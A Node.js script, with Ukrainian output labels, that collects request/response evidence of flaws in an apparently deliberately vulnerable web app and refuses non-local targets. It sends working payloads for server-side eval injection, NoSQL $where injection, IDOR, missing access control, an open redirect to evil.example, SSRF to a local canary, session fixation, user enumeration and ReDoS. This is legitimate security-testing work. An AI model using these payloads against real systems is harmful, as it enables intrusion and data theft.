"use strict";
// Captures real request/response evidence against the isolated local stand.
// node stand/evidence.js http://127.0.0.1:4000 vuln   (only 127.0.0.1 allowed)
const fs = require("fs");
const path = require("path");
const http = require("http");

const BASE = process.argv[2] || "http://127.0.0.1:4000";
const TAG = process.argv[3] || "run";
if (!["127.0.0.1", "localhost"].includes(new URL(BASE).hostname)) {
  console.error("Refusing non-local target:", BASE); process.exit(2);
}
const out = [];
const log = (s = "") => out.push(s);

function jar() {
  let cookie = "";
  return {
    cookie: () => cookie,
    async req(method, p, form) {
      const headers = {};
      if (cookie) headers.cookie = cookie;
      let body;
      if (form) { body = new URLSearchParams(form).toString(); headers["content-type"] = "application/x-www-form-urlencoded"; }
      const res = await fetch(BASE + p, { method, headers, body, redirect: "manual" });
      const set = res.headers.get("set-cookie");
      if (set) { const c = set.split(",").map((s) => s.split(";")[0]).filter((s) => /=/.test(s)); cookie = c.join("; "); }
      return { status: res.status, location: res.headers.get("location"), text: await res.text() };
    }
  };
}
const token = (html) => (html.match(/name="_csrf"\s+value="([^"]*)"/) || [])[1];
async function login(c, user, pw) {
  const g = await c.req("GET", "/login");
  const r = await c.req("POST", "/login", { userName: user, password: pw, _csrf: token(g.text) || "" });
  return r;
}
const clip = (t, n = 300) => (t || "").replace(/\s+/g, " ").trim().slice(0, n);

(async () => {
  const canary = http.createServer((q, s) => s.end("INTERNAL-ONLY secret=RGR-SSRF-CANARY-9F3A"));
  await new Promise((ok) => canary.listen(9124, "127.0.0.1", ok));

  log(`Докази експлуатації — стенд ${TAG} (${BASE})`);
  log(`Час: ${new Date().toISOString()}`);
  log("Облікові записи синтетичні; ціль ізольована на 127.0.0.1.");
  log("");

  const c = jar();
  const lr = await login(c, "user1", "User1_123");
  log(`Автентифікація user1: HTTP ${lr.status} → ${lr.location || "(без перенаправлення)"}`);
  log("");

  // V1 eval — a plain data string raises ReferenceError (it is executed, not stored);
  // a thrown expression reflects the computed marker, proving server-side evaluation
  { let g = await c.req("GET", "/contributions");
    const plain = await c.req("POST", "/contributions",
      { preTax: "RGR_PLAIN_STRING", afterTax: "1", roth: "1", _csrf: token(g.text) || "" });
    g = await c.req("GET", "/contributions");
    const proof = await c.req("POST", "/contributions",
      { preTax: "(function(){throw new Error('RGR-EVAL-PROOF-'+(6*7))})()", afterTax: "1", roth: "1", _csrf: token(g.text) || "" });
    log("V1 — SSJS eval() у /contributions");
    log("  Запит 1: POST /contributions  preTax=RGR_PLAIN_STRING  (звичайний рядок, не число)");
    log(`  Відповідь: HTTP ${plain.status}; ReferenceError (рядок виконано як код): ${/ReferenceError|is not defined/.test(plain.text)}`);
    log("  Запит 2: POST /contributions  preTax=(function(){throw new Error('RGR-EVAL-PROOF-'+(6*7))})()");
    log(`  Відповідь: HTTP ${proof.status}; у відповіді обчислений маркер RGR-EVAL-PROOF-42: ${proof.text.includes("RGR-EVAL-PROOF-42")}`);
    log("  Обидва результати неможливі, якщо вхід не виконується як JavaScript на сервері.");
    log(""); }

  // V2 nosql
  { const inj = "0'; return true; var x='";
    const r = await c.req("GET", "/allocations/2?threshold=" + encodeURIComponent(inj));
    const names = [...new Set((r.text.match(/Asset Allocations for ([A-Za-z ]+)/g) || []))];
    log("V2 — NoSQL $where-ін'єкція у /allocations");
    log(`  Запит:   GET /allocations/2?threshold=${inj}`);
    log(`  Відповідь: HTTP ${r.status}; повернуто записи: ${names.join("; ") || "(немає)"}`);
    log("  На виправленій версії той самий запит відхиляється (HTTP 400/500) без даних.");
    log(""); }

  // V3 idor
  { const r = await c.req("GET", "/allocations/3");
    const name = (r.text.match(/Asset Allocations for ([A-Za-z ]+)/) || [])[1];
    log("V3 — IDOR у /allocations/:userId");
    log("  Запит:   GET /allocations/3   (сесія user1, id=2)");
    log(`  Відповідь: HTTP ${r.status}; показано власника: ${name || "(немає)"}`);
    log(""); }

  // V4 benefits
  { const g = await c.req("GET", "/benefits");
    const p = await c.req("POST", "/benefits", { userId: "3", benefitStartDate: "2000-01-01", _csrf: token(g.text) || "" });
    log("V4 — Відсутній контроль доступу до /benefits");
    log(`  Запит:   GET /benefits   (звичайний user1)`);
    log(`  Відповідь: HTTP ${g.status}  (200 = адмін-сторінка доступна не-адміну)`);
    log(`  Запит:   POST /benefits  userId=3&benefitStartDate=2000-01-01 → HTTP ${p.status}`);
    log(""); }

  // V6 open redirect
  { const r = await c.req("GET", "/learn?url=" + encodeURIComponent("https://evil.example/phish"));
    log("V6 — Відкрите перенаправлення у /learn");
    log("  Запит:   GET /learn?url=https://evil.example/phish");
    log(`  Відповідь: HTTP ${r.status}  Location: ${r.location || "(немає)"}`);
    log(""); }

  // V7 ssrf
  { const u = "http://127.0.0.1:9124/?symbol=";
    const r = await c.req("GET", "/research?symbol=AAPL&url=" + encodeURIComponent(u));
    log("V7 — SSRF у /research");
    log(`  Запит:   GET /research?symbol=AAPL&url=${u}`);
    log(`  Відповідь: HTTP ${r.status}; містить секрет внутрішнього сервісу: ${/RGR-SSRF-CANARY/.test(r.text)}`);
    log(""); }

  // V8 auth
  { const pre = jar(); await pre.req("GET", "/login"); const before = pre.cookie();
    await login(pre, "user1", "User1_123"); const after = pre.cookie();
    const unknown = await (async () => { const z = jar(); return login(z, "nouser", "x"); })();
    const wrong = await (async () => { const z = jar(); return login(z, "user1", "wrongPassw0rd"); })();
    const msg = (t) => clip((t.match(/alert-danger[\s\S]*?<\/div>/) || [""])[0].replace(/<[^>]+>/g, " "), 80);
    log("V8 — Автентифікація та сесії");
    log(`  V8c session fixation: cookie до входу ≠ після входу? ${before.split(";")[0] !== after.split(";")[0]}`);
    log(`       (однаковість ідентифікатора = фіксація сесії можлива)`);
    log(`  V8b перелічення: помилка для невідомого користувача: "${msg(unknown.text)}"`);
    log(`                   помилка для хибного пароля:        "${msg(wrong.text)}"`);
    log(""); }

  // V9 redos
  { const g = await c.req("GET", "/profile");
    const t0 = Date.now();
    await c.req("POST", "/profile", { firstName: "A", lastName: "B", ssn: "", dob: "", address: "",
      bankAcc: "", bankRouting: "1".repeat(27) + "!", _csrf: token(g.text) || "" });
    log("V9 — ReDoS у валідації bankRouting (/profile)");
    log(`  Запит:   POST /profile  bankRouting="1"×27+"!"`);
    log(`  Час відповіді: ${Date.now() - t0} мс  (на вразливій версії зростає експоненційно з довжиною)`);
    log(""); }

  canary.close();
  const dir = path.join(__dirname, "evidence");
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, TAG + ".txt"), out.join("\n"));
  console.log(out.join("\n"));
})().catch((e) => { console.error(e); process.exit(1); });
